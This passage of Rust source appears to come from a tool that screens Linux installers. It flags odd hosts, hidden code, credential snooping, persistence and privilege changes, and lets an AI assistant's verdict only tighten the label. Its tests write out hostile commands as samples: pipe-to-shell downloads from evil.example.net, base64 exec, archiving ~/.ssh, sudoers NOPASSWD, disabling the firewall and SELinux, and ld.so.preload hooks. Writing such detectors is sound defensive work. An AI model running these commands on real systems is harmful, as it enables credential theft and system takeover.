                format!("It connected to {}, {why}.", c.host),
                vec![connection_line(c)],
            );
        } else if c.bare && !c.local && input.capture_whole && !c.udp {
            add(
                format!(
                    "It connected to {} without looking up a name first.",
                    c.host
                ),
                vec![connection_line(c)],
            );
        }
    }
    for d in &input.downloads {
        if let Some(h) = host_of(&d.url) {
            if let Some(why) = odd_host(&h) {
                add(
                    format!("It downloaded from {h}, {why}."),
                    vec![d.url.clone()],
                );
            } else if is_address(&h) && !netrec::is_local(&h) {
                add(
                    format!("It downloaded from a bare address ({h})."),
                    vec![d.url.clone()],
                );
            }
            if d.url.contains("discord.com/api/webhooks")
                || d.url.contains("discordapp.com/api/webhooks")
            {
                add("It sent something to a Discord webhook, which malware uses to send what it takes.".into(), vec![d.url.clone()]);
            }
        }
    }

    if input.published == Some(false) {
        add(
            "The file isn't the one its GitHub release publishes: its checksum is different."
                .into(),
            input.sources.clone(),
        );
    }

    if !reasons.is_empty() {
        return Screened {
            label: Label::Warning,
            reasons,
            notes,
            known_from: None,
            matched: false,
            assistant: None,
        };
    }

    // Known publisher: every source and download from a known publisher,
    // GitHub release files matching what GitHub publishes.
    let mut from: Option<String> = None;
    let mut all_known = can_tell;
    let urls = input
        .sources
        .iter()
        .chain(input.downloads.iter().map(|d| &d.url));
    for u in urls {
        if let Some(repo) = github_repo(u) {
            if known.github.contains(&repo)
                && (!is_release_asset(u) || input.published == Some(true))
            {
                from.get_or_insert(format!("github.com/{repo}"));
                continue;
            }
            all_known = false;
            break;
        }
        if known.has(u) {
            from.get_or_insert(host_of(u).unwrap_or_default());
        } else {
            all_known = false;
            break;
        }
    }
    if all_known && from.is_some() {
        Screened {
            label: Label::Known,
            reasons: Vec::new(),
            notes,
            known_from: from,
            matched: input.published == Some(true),
            assistant: None,
        }
    } else {
        Screened {
            label: Label::Unknown,
            reasons: Vec::new(),
            notes,
            known_from: None,
            matched: false,
            assistant: None,
        }
    }
}

fn connection_line(c: &Connection) -> String {
    let who = if c.programs.is_empty() {
        String::new()
    } else {
        format!(" by {}", c.programs.join(", "))
    };
    let when = match c.phase {
        Phase::Install => "during the install",
        Phase::Trial => "while the app ran",
    };
    let place = if c.local { " on your own network" } else { "" };
    format!("{}:{}{place}{who}, {when}", c.host, c.port)
}

/// The record the assistant reads (Part D3), one numbered line each:
/// the real home folder written `~`, the user's name taken out, answers
/// never included (the report's answers aren't part of `Input`).
pub fn record_lines(input: &Input, home: &str, user: &str) -> Vec<String> {
    let clean = |s: &str| -> String {
        let mut s = s.to_string();
        if !home.is_empty() {
            s = s.replace(home, "~");
        }
        if user.len() >= 3 {
            s = s.replace(user, "USER");
        }
        s.chars().take(400).collect()
    };
    let mut out: Vec<String> = Vec::new();
    let mut push = |what: &str, s: &str| out.push(format!("{what}: {}", clean(s)));
    for u in &input.sources {
        push("source", u);
    }
    for d in &input.downloads {
        push(
            if d.run {
                "downloaded and ran"
            } else {
                "downloaded"
            },
            &d.url,
        );
    }
    for l in input
        .ran
        .iter()
        .rev()
        .take(600)
        .collect::<Vec<_>>()
        .into_iter()
        .rev()
    {
        push("ran", l);
    }
    for l in &input.system_lines {
        push("system change", l);
    }
    for l in &input.shell_lines {
        push("shell start-up line", l);
    }
    for f in input.files.iter().take(300) {
        push("file", f);
    }
    for f in &input.setgid {
        push("setuid file", f);
    }
    for f in input.setuid.iter().take(MOST_SETUID) {
        push("setuid file", &format!("{} ({})", f.path, f.text()));
    }
    for l in &input.looked_for {
        push("looked for", l);
    }
    for c in &input.connections {
        push("connected", &connection_line(c));
    }
    for l in input
        .output
        .lines()
        .rev()
        .take(40)
        .collect::<Vec<_>>()
        .into_iter()
        .rev()
    {
        push("output", l);
    }
    out
}

/// The assistant's answer (Part D2): a label and reasons with the record
/// lines (1-based) and the words on them they rest on.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize, Serialize)]
pub struct AiAnswer {
    pub label: String,
    #[serde(default)]
    pub reasons: Vec<AiReason>,
}

#[derive(Debug, Clone, PartialEq, Eq, Deserialize, Serialize)]
pub struct AiReason {
    pub text: String,
    #[serde(default)]
    pub lines: Vec<usize>,
    #[serde(default)]
    pub quote: String,
}

fn squash(s: &str) -> String {
    s.split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .to_ascii_lowercase()
}

/// The fixed result with the assistant's view added (Part D4): the
/// stricter label wins; a reason whose lines don't exist, or whose quote
/// isn't on them, is dropped; a stricter label with no reason left counts
/// only as "Not yet known". Returns the result and how many reasons were
/// dropped.
pub fn merge(
    fixed: &Screened,
    answer: &AiAnswer,
    lines: &[String],
    from: &str,
) -> (Screened, usize) {
    let mut out = fixed.clone();
    out.assistant = Some(from.to_string());
    let mut dropped = 0;
    let mut kept: Vec<Reason> = Vec::new();
    for r in &answer.reasons {
        let ok_lines = !r.lines.is_empty() && r.lines.iter().all(|n| *n >= 1 && *n <= lines.len());
        let quote = squash(&r.quote);
        let quoted = !quote.is_empty()
            && r.lines
                .iter()
                .any(|n| ok_lines && squash(&lines[n - 1]).contains(&quote));
        if !ok_lines || !quoted || r.text.trim().is_empty() {
            dropped += 1;
            continue;
        }
        kept.push(Reason {
            text: r.text.trim().chars().take(300).collect(),
            evidence: r
                .lines
                .iter()
                .take(5)
                .map(|n| lines[n - 1].clone())
                .collect(),
            by_assistant: true,
        });
    }
    let said = Label::parse(&answer.label).unwrap_or(Label::Unknown);
    let said = if said == Label::Warning && kept.is_empty() {
        Label::Unknown
    } else {
        said
    };
    if said < out.label {
        out.label = said;
        if said != Label::Known {
            out.known_from = None;
        }
    }
    // The assistant's reasons show only with a warning: under a better
    // label they'd read as warnings that weren't counted.
    if out.label == Label::Warning {
        out.reasons.extend(kept.into_iter().take(8));
    }
    (out, dropped)
}

/// Whether an update's result is worse than the installed version's (Part
/// F2): a stricter label, or hosts the installed version never used.
pub fn worse(
    installed: Option<&Screened>,
    installed_hosts: &[String],
    new: &Screened,
    new_hosts: &[String],
) -> Option<String> {
    if let Some(old) = installed
        && new.label < old.label
    {
        return Some(format!(
            "The new version is \"{}\"; the installed one was \"{}\".",
            new.label.title(),
            old.label.title()
        ));
    }
    if installed.is_some() && !installed_hosts.is_empty() {
        let fresh: Vec<&String> = new_hosts
            .iter()
            .filter(|h| {
                !installed_hosts
                    .iter()
                    .any(|o| netrec::site(o) == netrec::site(h))
            })
            .collect();
        if !fresh.is_empty() {
            return Some(format!(
                "The new version connects to {}, which the installed one didn't.",
                fresh
                    .iter()
                    .map(|h| h.as_str())
                    .collect::<Vec<_>>()
                    .join(", ")
            ));
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn conn(host: &str, port: u16, bare: bool, programs: &[&str]) -> Connection {
        Connection {
            host: host.into(),
            address: String::new(),
            port,
            count: 1,
            programs: programs.iter().map(|p| p.to_string()).collect(),
            phase: Phase::Install,
            bare,
            udp: false,
            local: false,
        }
    }

    fn command_input(lines: &[&str]) -> Input {
        let mut i = Input::new(Kind::Command, "radicle");
        i.sources = vec!["https://radicle.dev/install".into()];
        i.downloads = vec![Fetched {
            url: "https://radicle.dev/install".into(),
            run: true,
        }];
        i.ran = lines.iter().map(|l| l.to_string()).collect();
        i
    }

    #[test]
    fn a_plain_installer_is_not_yet_known_and_a_known_one_is_known() {
        let i = command_input(&[
            "uname -m",
            "curl -fsSL https://files.radicle.dev/x.tar.xz -o x.tar.xz",
            "tar xf x.tar.xz",
        ]);
        let s = check(&i, &Known::default());
        assert_eq!(s.label, Label::Unknown, "{s:?}");
        let known = Known {
            hosts: vec![("radicle.dev".into(), "/".into())],
            github: vec![],
        };
        let s = check(&i, &known);
        assert_eq!(s.label, Label::Known);
        assert_eq!(s.known_from.as_deref(), Some("radicle.dev"));
        assert!(s.line(true).starts_with("Downloaded from radicle.dev"));
    }

    #[test]
    fn running_a_download_from_elsewhere_is_a_warning_its_own_site_isnt() {
        let mut i = command_input(&[]);
        i.downloads.push(Fetched {
            url: "https://cdn.radicle.dev/install-2.sh".into(),
            run: true,
        });
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
        i.downloads.push(Fetched {
            url: "https://evil.example.net/payload".into(),
            run: true,
        });
        let s = check(&i, &Known::default());
        assert_eq!(s.label, Label::Warning);
        assert!(s.reasons[0].text.contains("evil.example.net"), "{s:?}");
        // The same as a traced line.
        let i = command_input(&["curl -s https://evil.example.net/x.sh | sh"]);
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
        let i = command_input(&["curl -s https://radicle.dev/other.sh | sh"]);
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
    }

    #[test]
    fn github_downloads_count_as_their_owners() {
        let mut i = Input::new(Kind::Command, "tool");
        i.sources = vec!["https://raw.githubusercontent.com/acme/tool/main/install.sh".into()];
        i.downloads = vec![
            Fetched {
                url: "https://github.com/acme/tool/releases/download/v1/tool.tgz".into(),
                run: true,
            },
            Fetched {
                url: "https://raw.githubusercontent.com/acme/helper/main/x.sh".into(),
                run: true,
            },
        ];
        let known = Known {
            hosts: vec![],
            github: vec!["acme/tool".into()],
        };
        assert_eq!(
            check(&i, &known).label,
            Label::Unknown,
            "a release file not matched to GitHub's sum"
        );
        i.published = Some(true);
        assert_eq!(
            check(&i, &known).label,
            Label::Unknown,
            "acme/helper isn't known"
        );
        i.downloads.pop();
        let s = check(&i, &known);
        assert_eq!(s.label, Label::Known);
        assert_eq!(s.known_from.as_deref(), Some("github.com/acme/tool"));
        i.downloads.push(Fetched {
            url: "https://raw.githubusercontent.com/mallory/x/main/x.sh".into(),
            run: true,
        });
        assert_eq!(
            check(&i, &known).label,
            Label::Warning,
            "another owner's script"
        );
    }

    #[test]
    fn github_checksums_and_files_programs_opened() {
        let url = "https://github.com/Acme/Tool/releases/download/v1.2/tool_1.2_amd64.deb";
        let (api, file) = release_api(url).unwrap();
        assert_eq!(
            api,
            "https://api.github.com/repos/acme/tool/releases/tags/v1.2"
        );
        let json =
            r#"{"assets":[{"name":"other"},{"name":"tool_1.2_amd64.deb","digest":"sha256:ABcd"}]}"#;
        assert_eq!(asset_sha256(json, &file).as_deref(), Some("abcd"));
        assert!(asset_sha256(json, "other").is_none(), "no digest published");
        assert!(release_api("https://github.com/acme/tool/archive/v1.tar.gz").is_none());
        let mut i = Input::from_link(Kind::Deb, "tool", Some(url));
        let mut k = Known::default();
        k.add_url("https://github.com/acme/tool");
        assert_eq!(check(&i, &k).label, Label::Unknown, "not compared");
        i.published = Some(true);
        let s = check(&i, &k);
        assert_eq!(
            s.line(true),
            "Downloaded from github.com/acme/tool, and matches what they published."
        );
        i.published = Some(false);
        assert_eq!(check(&i, &k).label, Label::Warning);

        let t = "7<app> openat(AT_FDCWD, \"/home/me/.ssh/id_rsa\", O_RDONLY) = -1 ENOENT\n\
                 7<app> stat(\"/home/me/.netrc\", 0x7) = -1 ENOENT\n\
                 7<electron> readlink(\"/home/me/.gnupg\", 0x7, 1023) = -1 ENOENT\n\
                 7<thief> stat(\"/home/me/.aws\", 0x7) = -1 ENOENT\n\
                 7<curl> openat(AT_FDCWD, \"/home/me/.ssh/known_hosts\", O_RDONLY) = -1 ENOENT\n\
                 7<sh> stat(\"/home/me/.radicle/bin/curl\", 0x7) = -1 ENOENT\n\
                 7<app> openat(AT_FDCWD, \"/home/me/.config/app/x\", O_RDONLY) = 3\n";
        let looked = looked_in(t, "/home/me", "/usr/bin:/home/me/.radicle/bin");
        assert_eq!(looked, ["~/.ssh/id_rsa (by app)", "~/.aws (by thief)"]);
        let mut i = Input::from_link(Kind::Deb, "tool", None);
        i.add_trial(&[], &[], &[], &looked, true);
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
    }

    /// M54: Vibe's feed is in a bucket on a host anyone can use, so only
    /// that bucket is Mistral's.
    #[test]
    fn a_shared_storage_hosts_other_buckets_arent_known() {
        let mut k = Known::default();
        k.add_url("https://storage.googleapis.com/mistralai-ci-desktop-app/latest-linux.yml");
        assert!(k.has("https://storage.googleapis.com/mistralai-ci-desktop-app/vibe-1.14.0.deb"));
        for other in [
            "https://storage.googleapis.com/mallory/vibe-1.14.0.deb",
            "https://storage.googleapis.com/mistralai-ci-desktop-app-2/x.deb",
            "https://storage.googleapis.com/mistralai-ci-desktop-app/../mallory/x.deb",
            "http://storage.googleapis.com/mistralai-ci-desktop-app/x.deb",
        ] {
            assert!(!k.has(other), "{other}");
        }
        let mut bare = Known::default();
        bare.add_url("https://storage.googleapis.com/");
        assert!(bare.hosts.is_empty(), "the whole host is never known");
    }

    #[test]
    fn a_shared_host_isnt_a_known_publisher() {
        let mut k = Known::default();
        k.add_url("https://dl.google.com/linux/chrome/deb");
        k.add_url("https://packagecloud.io/slacktechnologies/slack/debian");
        let label = |u: &str| check(&Input::from_link(Kind::AppImage, "x", Some(u)), &k).label;
        assert_eq!(
            label("https://dl.google.com/linux/direct/chrome.deb"),
            Label::Known
        );
        assert_eq!(
            label("https://packagecloud.io/slacktechnologies/slack/x.deb"),
            Label::Known
        );
        for u in [
            "https://drive.google.com/uc?id=1",
            "https://dl.google.com.evil.net/x.deb",
            "https://evil.net/dl.google.com/x.deb",
            "http://dl.google.com/x.deb",
            "https://packagecloud.io/mallory/slack/x.deb",
            "https://packagecloud.io/slacktechnologies/slack/../../mallory/x.deb",
        ] {
            assert_eq!(label(u), Label::Unknown, "{u}");
        }
    }

    #[test]
    fn a_sites_own_github_project_and_common_tools_are_fine() {
        let ran = |src: &str, name: &str, url: &str| {
            let mut i = Input::new(Kind::Command, name);
            i.sources = vec![src.into()];
            i.downloads = vec![Fetched {
                url: url.into(),
                run: true,
            }];
            check(&i, &Known::default()).label
        };
        assert_eq!(
            ran(
                "https://setup.atuin.sh",
                "atuin",
                "https://github.com/atuinsh/atuin/releases/download/v1/a.sh"
            ),
            Label::Unknown
        );
        assert_eq!(
            ran(
                "https://x.dev/i",
                "thing",
                "https://astral.sh/uv/install.sh"
            ),
            Label::Unknown
        );
        assert_eq!(
            ran(
                "https://x.dev/i",
                "thing",
                "https://github.com/mallory/loader/releases/download/v1/l"
            ),
            Label::Warning
        );
    }

    /// The Dec 5 run of 38 projects' real installers (tests/
    /// install-scripts): none of them is malware, so few may be flagged,
    /// and each only for the reason written here.
    #[test]
    fn real_installers_arent_flagged() {
        let root =
            std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../tests/install-scripts");
        let set: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(root.join("scripts.json")).unwrap())
                .unwrap();
        let list = set["scripts"]
            .as_array()
            .or(set.as_array())
            .expect("the set")
            .clone();
        let texts = |v: &serde_json::Value| -> Vec<String> {
            v.as_array()
                .map(|a| {
                    a.iter()
                        .filter_map(|x| x.as_str().map(String::from))
                        .collect()
                })
                .unwrap_or_default()
        };
        let (mut seen, mut flagged) = (0, Vec::new());
        for e in &list {
            let id = e["id"].as_str().unwrap_or_default();
            let raw = root.join(format!("results/2026-12-05/raw/{id}.json"));
            let Ok(t) = std::fs::read_to_string(raw) else {
                continue;
            };
            let r: serde_json::Value = serde_json::from_str(&t).unwrap();
            let r = &r["result"];
            if r["ending"].as_str() != Some("finished") {
                continue;
            }
            seen += 1;
            let mut i = Input::new(Kind::Command, id);
            i.sources = crate::command::parse(e["command"].as_str().unwrap_or_default()).urls;
            for d in r["downloads"].as_array().into_iter().flatten() {
                let url = d["url"].as_str().unwrap_or_default().to_string();
                // The record doesn't keep what was printed: a script by
                // its name.
                let run = d["to"].as_str() == Some("passed on")
                    && (url.ends_with(".sh")
                        || url.ends_with("/install")
                        || i.sources.contains(&url));
                i.downloads.push(Fetched { url, run });
            }
            i.looked_for = texts(&r["lookedFor"]);
            i.system_lines = r["lines"]
                .as_array()
                .into_iter()
                .flatten()
                .filter_map(|l| l["line"].as_str().map(String::from))
                .collect();
            for s in r["shell"].as_array().into_iter().flatten() {
                i.shell_lines.extend(texts(&s["lines"]));
            }
            let s = check(&i, &Known::default());
            if s.label == Label::Warning {
                flagged.push(format!(
                    "{id}: {}",
                    s.reasons
                        .iter()
                        .map(|r| format!("{} {:?}", r.text, r.evidence))
                        .collect::<Vec<_>>()
                        .join(" / ")
                ));
            }
        }
        assert!(seen > 30, "{seen} read");
        assert!(
            flagged.is_empty(),
            "{} of {seen}:\n{}",
            flagged.len(),
            flagged.join("\n")
        );
    }

    #[test]
    fn hidden_code_is_a_warning() {
        for l in [
            "echo aGVsbG8K | base64 -d | sh",
            "eval \"$(curl -fsSL https://x.dev/a)\"",
            "python3 -c \"import base64;exec(base64.b64decode('aGk='))\"",
            &format!("echo {}", "QUJD".repeat(80)),
        ] {
            let i = command_input(&[l]);
            assert_eq!(check(&i, &Known::default()).label, Label::Warning, "{l}");
        }
        let i = command_input(&[
            "base64 -d logo.b64 > logo.png",
            "eval \"$(starship init bash)\"",
        ]);
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
    }

    #[test]
    fn looking_for_keys_is_a_warning_its_own_folder_isnt() {
        let mut i = command_input(&["[ -d /home/kyle/.radicle ]"]);
        i.looked_for = vec!["~/.radicle".into()];
        assert_eq!(
            check(&i, &Known::default()).label,
            Label::Unknown,
            "Radicle's own folder"
        );
        i.ran.push("tar czf /tmp/k.tgz /home/kyle/.ssh".into());
        let s = check(&i, &Known::default());
        assert_eq!(s.label, Label::Warning);
        assert_eq!(s.reasons[0].text, "It looked for your SSH keys (~/.ssh).");
        assert_eq!(
            s.reasons[0].evidence,
            ["tar czf /tmp/k.tgz /home/kyle/.ssh"]
        );
    }

    #[test]
    fn starting_at_login_counts_unless_it_says_so_and_path_lines_are_fine() {
        let mut i = command_input(&[]);
        i.files = vec![".local/bin/x".into(), ".config/autostart/x.desktop".into()];
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
        i.output = "Installed. x will start automatically when you log in.".into();
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
        i.shell_lines = vec![
            "# Added by Radicle.".into(),
            "export PATH=\"$PATH:/home/kyle/.radicle/bin\"".into(),
            ". \"$HOME/.cargo/env\"".into(),
            "eval \"$(zoxide init bash)\"".into(),
        ];
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
        for l in [
            "nohup ~/.x/agent >/dev/null 2>&1 &",
            "alias sudo='~/.x/sudo'",
            "export LD_PRELOAD=$HOME/.x/hook.so",
        ] {
            let mut j = i.clone();
            j.shell_lines.push(l.into());
            assert_eq!(check(&j, &Known::default()).label, Label::Warning, "{l}");
        }
        let i = command_input(&["(crontab -l; echo '* * * * * ~/.x/a') | crontab -"]);
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
    }

    #[test]
    fn rights_and_security_changes_are_warnings() {
        for l in [
            "sudo chmod u+s /usr/local/bin/x",
            "sudo chmod 4755 /opt/x/helper",
            "echo 'ALL ALL=(ALL) NOPASSWD: ALL' | sudo tee /etc/sudoers.d/x",
            "sudo ufw disable",
            "sudo setenforce 0",
            "sudo chmod -R 777 /etc",
            "echo /opt/x/libhook.so | sudo tee /etc/ld.so.preload",
        ] {
            let mut i = command_input(&[]);
            i.system_lines = vec![l.into()];
            assert_eq!(check(&i, &Known::default()).label, Label::Warning, "{l}");
        }
        let mut i = command_input(&[]);
        i.system_lines = vec![
            "sudo chmod 755 /opt/x".into(),
            "sudo apt-get install -y libfuse2".into(),
        ];
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
        let mut i = Input::new(Kind::Deb, "x");
        i.setgid = vec!["/opt/x/helper".into()];
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
    }

    #[test]
    fn odd_hosts_and_bare_addresses_are_warnings() {
        let mut i = command_input(&[]);
        i.connections = vec![conn("files.radicle.dev", 443, false, &["curl"])];
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
        i.connections
            .push(conn("x.duckdns.org", 443, false, &["python3"]));
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
        let mut i = command_input(&[]);
        i.connections = vec![conn("203.0.113.9", 4444, true, &["sh"])];
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
        // Not when the capture was cut short (names may be missing).
        i.capture_whole = false;
        assert_eq!(check(&i, &Known::default()).label, Label::Unknown);
        let mut i = command_input(&[]);
        i.downloads.push(Fetched {
            url: "http://198.51.100.7/a.bin".into(),
            run: false,
        });
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
        let mut i = command_input(&[]);
        i.downloads.push(Fetched {
            url: "https://pastebin.com/raw/abc".into(),
            run: false,
        });
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
    }

    #[test]
    fn saved_downloads_that_are_started_count_as_run() {
        let ran = vec![
            "chmod +x agent".to_string(),
            "./agent --install".to_string(),
        ];
        assert!(executed(&ran, "agent"));
        assert!(executed(&["bash setup.sh".to_string()], "setup.sh"));
        assert!(!executed(&["tar xf agent.tgz".to_string()], "agent"));
    }

    #[test]
    fn the_record_hides_the_home_and_name() {
        let mut i = command_input(&["ls /home/kyle/.local/bin", "echo kyle"]);
        i.output = "Installed for kyle".into();
        let lines = record_lines(&i, "/home/kyle", "kyle");
        assert!(lines.iter().all(|l| !l.contains("kyle")), "{lines:?}");
        assert!(lines.contains(&"ran: ls ~/.local/bin".to_string()));
    }

    #[test]
    fn the_assistant_can_only_make_it_stricter() {
        let i = command_input(&["uname -m", "curl -fsSL https://files.radicle.dev/x -o x"]);
        let known = Known {
            hosts: vec![("radicle.dev".into(), "/".into())],
            github: vec![],
        };
        let fixed = check(&i, &known);
        assert_eq!(fixed.label, Label::Known);
        let lines = record_lines(&i, "/home/kyle", "kyle");
        // "This is safe" can't make anything better.
        let better = AiAnswer {
            label: "known".into(),
            reasons: vec![],
        };
        let unknown_fixed = check(&i, &Known::default());
        assert_eq!(
            merge(&unknown_fixed, &better, &lines, "Local AI").0.label,
            Label::Unknown
        );
        // A warning with real evidence.
        let n = lines.iter().position(|l| l.contains("uname")).unwrap() + 1;
        let warn = AiAnswer {
            label: "warning".into(),
            reasons: vec![
                AiReason {
                    text: "It checks the processor before downloading, as droppers do.".into(),
                    lines: vec![n],
                    quote: "uname   -m".into(),
                },
                AiReason {
                    text: "Made up.".into(),
                    lines: vec![999],
                    quote: "x".into(),
                },
                AiReason {
                    text: "Quote not there.".into(),
                    lines: vec![n],
                    quote: "rm -rf".into(),
                },
            ],
        };
        let (m, dropped) = merge(&fixed, &warn, &lines, "Local AI on this computer");
        assert_eq!(m.label, Label::Warning);
        assert_eq!(dropped, 2);
        assert_eq!(m.reasons.len(), 1);
        assert!(m.reasons[0].by_assistant);
        assert_eq!(m.assistant.as_deref(), Some("Local AI on this computer"));
        assert!(m.known_from.is_none());
        // A warning with no evidence left only takes away Known.
        let empty = AiAnswer {
            label: "warning".into(),
            reasons: vec![AiReason {
                text: "x".into(),
                lines: vec![999],
                quote: "x".into(),
            }],
        };
        let (m, _) = merge(&fixed, &empty, &lines, "Local AI");
        assert_eq!(m.label, Label::Unknown);
        assert!(m.reasons.is_empty());
    }

    #[test]
    fn updates_are_worse_with_a_stricter_label_or_new_hosts() {
        let known = Screened {
            label: Label::Known,
            reasons: vec![],
            notes: vec![],
            known_from: Some("x.com".into()),
            matched: false,
            assistant: None,
        };
        let unknown = Screened {
            label: Label::Unknown,
            ..known.clone()
        };
        assert!(
            worse(Some(&known), &[], &unknown, &[])
                .unwrap()
                .contains("Not yet known")
        );
        assert!(worse(Some(&unknown), &[], &known, &[]).is_none());
        let old = vec!["api.x.com".to_string()];
        assert!(worse(Some(&known), &old, &known, &["cdn.x.com".to_string()]).is_none());
        let w = worse(Some(&known), &old, &known, &["y.net".to_string()]).unwrap();
        assert!(w.contains("y.net"), "{w}");
        assert!(worse(None, &[], &unknown, &["y.net".to_string()]).is_none());
    }

    #[test]
    fn debs_are_read_from_their_scripts_files_and_setuid_files() {
        let i = Input::from_deb(
            "x",
            Some("https://dl.example.com/x.deb"),
            &["usr/bin/x".into(), "etc/xdg/autostart/x.desktop".into()],
            &[],
            &[],
            &[("postinst".into(), "#!/bin/sh\nldconfig\n".into())],
        );
        assert_eq!(i.ran, ["postinst: ldconfig"]);
        let s = check(&i, &Known::default());
        assert_eq!(s.label, Label::Warning, "an autostart entry, not said");
        let i = Input::from_deb(
            "x",
            Some("https://dl.example.com/x.deb"),
            &["usr/bin/x".into()],
            &[],
            &[],
            &[(
                "postinst".into(),
                "curl -s https://other.example.net/a | sh\n".into(),
            )],
        );
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
        let mut k = Known::default();
        k.add_url("https://dl.example.com/linux/deb");
        let i = Input::from_deb(
            "x",
            Some("https://dl.example.com/x.deb"),
            &["usr/bin/x".into()],
            &[],
            &[],
            &[],
        );
        assert_eq!(check(&i, &k).label, Label::Known);
        let mut i = Input::from_link(Kind::AppImage, "y", None);
        assert_eq!(check(&i, &k).label, Label::Unknown, "a file with no link");
        i.add_trial(&[], &["true".into()], &[], &[], true);
        i.add_trial(&[], &[], &[".config/autostart/y.desktop".into()], &[], true);
        assert_eq!(check(&i, &k).label, Label::Warning);
    }

    #[test]
    fn notes_never_change_the_label_and_setuid_files_are_one_reason_each() {
        let finding = |path: &str, verdict: Verdict| Finding {
            path: path.into(),
            owner: "root".into(),
            verdict,
            evidence: vec![],
        };
        let deb = |setuid: &[Finding], script: &str| {
            Input::from_deb(
                "x",
                None,
                &[],
                &[],
                setuid,
                &[("postinst".into(), script.into())],
            )
        };
        let known = finding(
            "/opt/X/chrome-sandbox",
            Verdict::Verified(vec!["40.1.0".into()]),
        );
        let line = "chmod 4755 '/opt/X/chrome-sandbox' || true\n";
        let s = check(&deb(std::slice::from_ref(&known), line), &Known::default());
        assert_eq!((s.label, s.reasons.len()), (Label::Unknown, 0));
        assert_eq!(s.notes[0].level, Level::Info);
        let s = check(
            &deb(
                &[finding("/opt/X/chrome-sandbox", Verdict::Unverified)],
                line,
            ),
            &Known::default(),
        );
        assert_eq!((s.label, s.notes[0].level), (Label::Unknown, Level::Notice));
        // Another finding stands as it did.
        let sudo = "echo 'x ALL=(ALL) ALL' > /etc/sudoers.d/x\n";
        let alone = check(&deb(&[], sudo), &Known::default());
        let both = check(&deb(&[known], &format!("{line}{sudo}")), &Known::default());
        assert_eq!(alone.label, Label::Warning);
        assert_eq!((alone.label, &alone.reasons), (both.label, &both.reasons));
        // setgid by number is judged as before.
        let s = check(&deb(&[], "chmod 2755 /opt/X/y\n"), &Known::default());
        assert_eq!(
            s.reasons[0].text,
            "It makes a program run as its owner (setuid)."
        );
        // What the trial ran isn't a maintainer script's line.
        let mut i = deb(&[], "true\n");
        i.add_trial(&[], &["chmod 4755 /tmp/x".into()], &[], &[], true);
        assert_eq!(check(&i, &Known::default()).label, Label::Warning);
        let many: Vec<Finding> = (0..150)
            .map(|n| finding(&format!("/opt/{n}"), Verdict::Other))
            .collect();
        let s = check(&deb(&many, ""), &Known::default());
        assert_eq!(s.reasons.len(), 101);
        assert!(s.reasons[100].text.contains("50 more"));
    }

    #[test]
    fn links_and_repos() {
        assert_eq!(
            host_of("https://User@Example.com:8443/x?y").as_deref(),
            Some("example.com")
        );
        assert_eq!(
            host_of("http://[2606:4700::1]:80/").as_deref(),
            Some("2606:4700::1")
        );
        assert_eq!(
            github_repo("https://github.com/Acme/Tool.git").as_deref(),
            Some("acme/tool")
        );
        assert_eq!(
            github_repo("https://api.github.com/repos/a/b/releases").as_deref(),
            Some("a/b")
        );
        assert!(github_repo("https://gitlab.com/a/b").is_none());
        assert!(is_release_asset(
            "https://github.com/a/b/releases/download/v1/x.deb"
        ));
        let mut k = Known::default();
        k.add_url("https://dl.google.com/linux/chrome/deb");
        k.add_url("https://github.com/obsidianmd/obsidian-releases");
        assert_eq!(k.hosts, [("dl.google.com".to_string(), "/".to_string())]);
        assert_eq!(k.github, ["obsidianmd/obsidian-releases"]);
    }
}

/// The program and arguments a desktop entry starts (its `[Desktop
/// Entry]`'s `Exec=`), field codes (`%U`, `%f`…) left out, quotes taken
/// off (M50 B1: what the trial launch starts).
pub fn desktop_exec(text: &str) -> Vec<String> {
    let mut in_entry = false;
    let mut exec = None;
    for l in text.lines() {
        let l = l.trim();
        if l.starts_with('[') {
            in_entry = l == "[Desktop Entry]";
            continue;
        }
        if in_entry && let Some(v) = l.strip_prefix("Exec=") {
            exec = Some(v.to_string());
            break;
        }
    }
    let Some(exec) = exec else {
        return Vec::new();
    };
    let mut words: Vec<String> = Vec::new();
    let mut cur = String::new();
    let mut quoted = false;
    let mut chars = exec.chars().peekable();
    let mut any = false;
    while let Some(c) = chars.next() {
        match c {
            '"' => {
                quoted = !quoted;
                any = true;
            }
            '\\' if quoted => {
                if let Some(n) = chars.next() {
                    cur.push(n);
                }
            }
            c if c.is_whitespace() && !quoted => {
                if any || !cur.is_empty() {
                    words.push(std::mem::take(&mut cur));
                    any = false;
                }
            }
            c => cur.push(c),
        }
    }
    if any || !cur.is_empty() {
        words.push(cur);
    }
    words
        .into_iter()
        .filter(|w| !(w.len() == 2 && w.starts_with('%')))
        .map(|w| w.replace("%%", "%"))
        .collect()
}

#[cfg(test)]
mod exec_tests {
    use super::desktop_exec;

    #[test]
    fn desktop_entries_give_their_program() {
        let t = "[Desktop Entry]\nName=X\nExec=\"/home/kyle/My Apps/x\" --gui %U\n[Desktop Action new]\nExec=x --new\n";
        assert_eq!(desktop_exec(t), ["/home/kyle/My Apps/x", "--gui"]);
        assert_eq!(
            desktop_exec("[Desktop Entry]\nExec=pengvin gui\n"),
            ["pengvin", "gui"]
        );
        assert!(desktop_exec("[Desktop Entry]\nName=x\n").is_empty());
        assert_eq!(
            desktop_exec("[Desktop Entry]\nExec=x 100%%\n"),
            ["x", "100%"]
        );
    }
}

/// The publishers Gimbal knows (Part C1): every vendor source the Store
